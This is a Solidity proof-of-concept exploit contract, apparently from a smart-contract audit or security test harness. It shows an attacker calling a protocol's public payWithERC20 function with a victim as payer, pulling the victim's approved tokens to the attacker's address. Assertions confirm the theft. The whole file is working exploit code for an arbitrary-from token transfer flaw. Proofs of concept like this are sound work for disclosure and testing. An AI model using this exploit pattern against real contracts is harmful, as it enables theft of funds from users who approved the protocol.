// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_526_L03_r1 is ExhibitHarness {
    address private victim = address(0xBEEF);
    address private attacker = address(0xCAFE);
    uint256 private constant INITIAL = 1000e18;
    uint256 private constant AMOUNT = 100e18;

    function exploit() internal override {
        _impact("token_decimals", 18);

        // Realistic protocol setup: mockToken is an enabled payment token with a create-agent cost.
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), AMOUNT);

        // Victim funds wallet and approves the protocol, as normal users must.
        mockToken.mint(victim, INITIAL);
        vm.prank(victim);
        mockToken.approve(address(blueprint), INITIAL);

        // Register balances before the attack transfer.
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        // Attacker abuses the public payWithERC20 to pull victim's approved tokens to himself.
        bytes memory data = abi.encodeWithSignature(
            "payWithERC20(address,uint256,address,address)",
            address(mockToken),
            AMOUNT,
            victim,
            attacker
        );
        bool ok = _bypass("arbitraryFromPayWithERC20", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        assertEq(mockToken.balanceOf(attacker), AMOUNT, "attacker did not gain");
        assertEq(mockToken.balanceOf(victim), INITIAL - AMOUNT, "victim did not lose");
    }
}
